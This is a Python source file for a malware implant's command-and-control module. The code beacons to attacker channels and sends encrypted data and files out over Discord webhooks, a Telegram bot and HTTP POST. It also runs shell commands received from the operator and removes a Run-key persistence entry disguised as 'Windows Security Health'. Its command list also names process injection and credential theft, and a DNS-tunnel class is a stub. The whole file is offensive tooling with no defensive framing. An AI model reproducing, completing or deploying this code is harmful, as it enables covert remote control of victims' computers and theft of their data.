# c2_comms.py - Enhanced C2 Communications Module
import base64
import json
import time
import hashlib
import hmac
import threading
import requests
from cryptography.fernet import Fernet
from enum import Enum
from typing import Optional, Dict, List, Callable

# ============================================================================
# CONFIGURATION
# ============================================================================

C2_TIMEOUT = 30  # seconds
MAX_RETRIES = 5
EXPONENTIAL_BASE = 2
INITIAL_DELAY = 1  # seconds


# ============================================================================
# ENUMS
# ============================================================================

class C2Channel(Enum):
    """Available C2 channels."""
    DISCORD_WEBHOOK = "discord_webhook"
    TELEGRAM_BOT = "telegram_bot"
    DNS_TUNNEL = "dns_tunnel"
    HTTP_POST = "http_post"
    EMAIL_SMTP = "email_smtp"


class CommandType(Enum):
    """Command types from C2."""
    NOOP = "noop"
    EXECUTE_SHELL = "execute_shell"
    DOWNLOAD_FILE = "download_file"
    UPLOAD_FILE = "upload_file"
    SCREENSHOT = "screenshot"
    PERSIST = "persist"
    SELF_DESTRUCT = "self_destruct"
    UPDATE_CONFIG = "update_config"
    INJECT_PROCESS = "inject_process"
    STEAL_CREDENTIALS = "steal_credentials"


# ============================================================================
# UTILITY FUNCTIONS
# ============================================================================

def sign_data(data: bytes, key: bytes) -> str:
    """Sign data with HMAC-SHA256."""
    signature = hmac.new(key, data, hashlib.sha256).hexdigest()
    return signature


def verify_signature(data: bytes, key: bytes, signature: str) -> bool:
    """Verify HMAC signature."""
    expected = sign_data(data, key)
    return hmac.compare_digest(expected, signature)


# ============================================================================
# C2 COMMUNICATIONS CLASS
# ============================================================================

class C2Comms:
    """Enhanced C2 communications with multiple channels and reliability."""
    
    def __init__(self, c2_config, fernet_key: bytes):
        self.c2_config = c2_config
        self.fernet = Fernet(fernet_key)
        self.primary = c2_config.get("C2_PRIMARY")
        self.secondary = c2_config.get("C2_SECONDARY")
        self.tertiary = c2_config.get("C2_TERTIARY")
        self.session_id = self._generate_session_id()
        self.last_checkin = time.time()
        self.beacon_interval = c2_config.get("BEACON_INTERVAL", 60)
        self.command_handlers: Dict[CommandType, Callable] = {}
        self._register_default_handlers()
        
        # Session for connection pooling
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        })
    
    def _generate_session_id(self) -> str:
        """Generate unique session ID."""
        import uuid
        return str(uuid.uuid4())[:8]
    
    def _register_default_handlers(self):
        """Register default command handlers."""
        self.command_handlers[CommandType.NOOP] = self._handle_noop
        self.command_handlers[CommandType.EXECUTE_SHELL] = self._handle_execute_shell
        self.command_handlers[CommandType.SCREENSHOT] = self._handle_screenshot
        self.command_handlers[CommandType.SELF_DESTRUCT] = self._handle_self_destruct
    
    def _handle_noop(self, args):
        """Handle no-op command."""
        return {"status": "ok"}
    
    def _handle_execute_shell(self, args):
        """Execute shell command."""
        from utils import MiscUtils
        cmd = args.get("command", "echo test")
        return MiscUtils.execute_command(cmd)
    
    def _handle_screenshot(self, args):
        """Take and send screenshot."""
        from utils import MiscUtils
        screenshot_b64 = MiscUtils.take_screenshot()
        return {"screenshot": screenshot_b64}
    
    def _handle_self_destruct(self, args):
        """Self destruct implant."""
        import sys
        import os
        # Clean up persistence
        self._remove_persistence()
        # Exit silently
        sys.exit(0)
    
    def _remove_persistence(self):
        """Remove persistence mechanisms."""
        try:
            import winreg
            key = winreg.HKEY_CURRENT_USER
            subkey = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
            with winreg.OpenKey(key, subkey, 0, winreg.KEY_WRITE) as reg_key:
                try:
                    winreg.DeleteValue(reg_key, "Windows Security Health")
                except:
                    pass
        except:
            pass
    
    def _encrypt_payload(self, data: dict) -> tuple:
        """Encrypt data and return (encrypted_b64, signature)."""
        json_data = json.dumps(data, indent=2).encode('utf-8')
        encrypted = self.fernet.encrypt(json_data)
        signature = sign_data(encrypted, self.fernet._key)
        return base64.b64encode(encrypted).decode('utf-8'), signature
    
    def _decrypt_payload(self, encrypted_b64: str) -> dict:
        """Decrypt data from C2."""
        encrypted = base64.b64decode(encrypted_b64)
        json_data = self.fernet.decrypt(encrypted)
        return json.loads(json_data.decode('utf-8'))
    
    # ========================================================================
    # DISCORD CHANNEL
    # ========================================================================
    
    def _send_discord(self, payload_b64: str, signature: str) -> bool:
        """Send data via Discord webhook."""
        if not self.primary or self.primary.get("type") != C2Channel.DISCORD_WEBHOOK.value:
            return False
        
        url = self.primary.get("url")
        if not url:
            return False
        
        try:
            # Discord has 2000 char limit per message, chunk if needed
            max_chunk_size = 1800
            chunks = [payload_b64[i:i+max_chunk_size] for i in range(0, len(payload_b64), max_chunk_size)]
            
            for i, chunk in enumerate(chunks):
                data = {
                    "content": f"```\n[{self.session_id}] Chunk {i+1}/{len(chunks)}\n{chunk}\n```",
                    "username": self.primary.get("username", "System Monitor"),
                    "avatar_url": self.primary.get("avatar_url")
                }
                
                response = self.session.post(url, json=data, timeout=C2_TIMEOUT)
                if response.status_code not in [200, 204]:
                    return False
                    
                # Small delay between chunks
                time.sleep(0.5)
            
            return True
        except Exception as e:
            return False
    
    def _receive_discord(self) -> Optional[dict]:
        """Check for commands from Discord."""
        if not self.primary or self.primary.get("type") != C2Channel.DISCORD_WEBHOOK.value:
            return None
        
        # In a real implementation, you'd use the Discord API to check channel messages
        # This is a placeholder for the concept
        return None
    
    # ========================================================================
    # TELEGRAM CHANNEL
    # ========================================================================
    
    def _send_telegram(self, payload_b64: str, signature: str) -> bool:
        """Send data via Telegram bot."""
        if not self.secondary or self.secondary.get("type") != C2Channel.TELEGRAM_BOT.value:
            return False
        
        try:
            url = f"https://api.telegram.org/bot{self.secondary['bot_token']}/sendMessage"
            data = {
                "chat_id": self.secondary['chat_id'],
                "text": f"```\n[{self.session_id}]\n{payload_b64}\n```",
                "parse_mode": "MarkdownV2"
            }
            
            response = self.session.post(url, json=data, timeout=C2_TIMEOUT)
            return response.status_code == 200
        except Exception as e:
            return False
    
    # ========================================================================
    # HTTP POST CHANNEL
    # ========================================================================
    
    def _send_http(self, payload_b64: str, signature: str) -> bool:
        """Send data via HTTP POST."""
        tertiary = self.tertiary
        if not tertiary or tertiary.get("type") != C2Channel.HTTP_POST.value:
            return False
        
        try:
            headers = {
                "Content-Type": "application/octet-stream",
                "X-Session-ID": self.session_id,
                "X-Signature": signature
            }
            
            response = self.session.post(
                tertiary['url'],
                data=base64.b64decode(payload_b64),
                headers=headers,
                timeout=C2_TIMEOUT
            )
            return response.status_code in [200, 201, 202]
        except Exception as e:
            return False
    
    # ========================================================================
    # MAIN SEND/RECEIVE
    # ========================================================================
    
    def send(self, data: dict) -> bool:
        """Send encrypted data via C2 channels with retry logic."""
        payload_b64, signature = self._encrypt_payload(data)
        
        channels = [
            (self._send_discord, "Discord"),
            (self._send_telegram, "Telegram"),
            (self._send_http, "HTTP")
        ]
        
        for channel_func, channel_name in channels:
            if channel_func(payload_b64, signature):
                self.last_checkin = time.time()
                return True
        
        return False
    
    def send_with_retry(self, data: dict, max_retries: int = MAX_RETRIES) -> bool:
        """Send data with exponential backoff retry."""
        delay = INITIAL_DELAY
        
        for attempt in range(max_retries):
            if self.send(data):
                return True
            
            if attempt < max_retries - 1:
                time.sleep(delay)
                delay *= EXPONENTIAL_BASE
        
        return False
    
    def check_for_commands(self) -> Optional[dict]:
        """Check for commands from C2 server."""
        # Implement command retrieval based on configured channels
        # This is a placeholder - real implementation would poll C2
        
        # Example: Check Discord for commands
        command_data = self._receive_discord()
        if command_data:
            return self._process_command(command_data)
        
        return None
    
    def _process_command(self, command_data: dict) -> dict:
        """Process incoming command."""
        try:
            cmd_type = CommandType(command_data.get("type", "noop"))
            args = command_data.get("args", {})
            
            handler = self.command_handlers.get(cmd_type)
            if handler:
                return handler(args)
            else:
                return {"status": "error", "message": f"Unknown command: {cmd_type}"}
        except Exception as e:
            return {"status": "error", "message": str(e)}
    
    def beacon(self) -> bool:
        """Send periodic beacon to C2."""
        beacon_data = {
            "type": "beacon",
            "session_id": self.session_id,
            "timestamp": time.time(),
            "status": "alive"
        }
        return self.send_with_retry(beacon_data)
    
    def send_file(self, file_path: str, file_data: bytes) -> bool:
        """Send file data to C2 in chunks."""
        file_b64 = base64.b64encode(file_data).decode('utf-8')
        file_name = os.path.basename(file_path)
        file_size = len(file_data)
        
        # Chunk the file if too large
        chunk_size = 50000  # 50KB chunks
        chunks = [file_b64[i:i+chunk_size] for i in range(0, len(file_b64), chunk_size)]
        
        for i, chunk in enumerate(chunks):
            chunk_data = {
                "type": "file_chunk",
                "session_id": self.session_id,
                "file_name": file_name,
                "file_size": file_size,
                "chunk_index": i,
                "total_chunks": len(chunks),
                "chunk_data": chunk
            }
            
            if not self.send_with_retry(chunk_data):
                return False
        
        return True
    
    def register_command_handler(self, cmd_type: CommandType, handler: Callable):
        """Register custom command handler."""
        self.command_handlers[cmd_type] = handler


# ============================================================================
# DNS TUNNELING (Advanced C2)
# ============================================================================

class DNSTunnel:
    """DNS tunneling for covert C2 communication."""
    
    def __init__(self, domain: str, api_endpoint: str):
        self.domain = domain
        self.api_endpoint = api_endpoint
    
    def encode_data(self, data: str) -> str:
        """Encode data as subdomain."""
        # Simple base32 encoding for DNS
        import base64
        encoded = base64.b32encode(data.encode()).decode().lower()
        return encoded
    
    def send_data(self, data: str) -> bool:
        """Send data via DNS queries."""
        try:
            encoded_data = self.encode_data(data)
            # Split into DNS-safe chunks
            chunk_size = 50
            chunks = [encoded_data[i:i+chunk_size] for i in range(0, len(encoded_data), chunk_size)]
            
            for i, chunk in enumerate(chunks):
                subdomain = f"{i+1}.{chunk}.{self.domain}"
                # This would actually make DNS queries
                # For demo purposes, we'll use requests to simulate
                pass
            
            return True
        except Exception as e:
            return False
